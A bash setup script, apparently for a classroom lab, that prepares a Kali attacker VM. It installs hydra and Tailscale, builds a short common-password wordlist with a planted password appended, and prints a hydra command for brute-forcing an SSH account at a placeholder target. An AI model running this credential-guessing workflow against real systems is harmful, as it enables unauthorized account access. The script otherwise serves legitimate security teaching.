#!/bin/bash
# Run on Kali attacker VM (P2).
set -euo pipefail

sudo apt update
sudo apt install -y hydra curl

# Tailscale (do NOT use --ssh)
if ! command -v tailscale >/dev/null 2>&1; then
  curl -fsSL https://tailscale.com/install.sh | sh
fi

# Wordlist
mkdir -p "$HOME/bruteforce-lab"
if [ -f /usr/share/wordlists/rockyou.txt.gz ] && [ ! -f /usr/share/wordlists/rockyou.txt ]; then
  sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz || true
fi

if [ -f /usr/share/wordlists/rockyou.txt ]; then
  head -n 100 /usr/share/wordlists/rockyou.txt > "$HOME/bruteforce-lab/wordlist.txt"
else
  cat > "$HOME/bruteforce-lab/wordlist.txt" <<'EOF'
123456
password
123456789
qwerty
abc123
letmein
admin
welcome
dragon
football
iloveyou
azerty
maroc
casablanca
password1
utilisateur
test123
soleil
soleil1
EOF
fi

grep -qxF 'soleil1' "$HOME/bruteforce-lab/wordlist.txt" || echo 'soleil1' >> "$HOME/bruteforce-lab/wordlist.txt"

echo
echo "Kali prep done."
echo "Wordlist: $HOME/bruteforce-lab/wordlist.txt ($(wc -l < "$HOME/bruteforce-lab/wordlist.txt") lines)"
echo
echo "Next:"
echo "  sudo tailscale up        # do NOT use --ssh"
echo "  tailscale ip -4"
echo "  ping <TARGET_IP>"
echo "  ssh utilisateur_faible@<TARGET_IP>"
echo "  time hydra -l utilisateur_faible -P ~/bruteforce-lab/wordlist.txt -t 4 ssh://<TARGET_IP>"
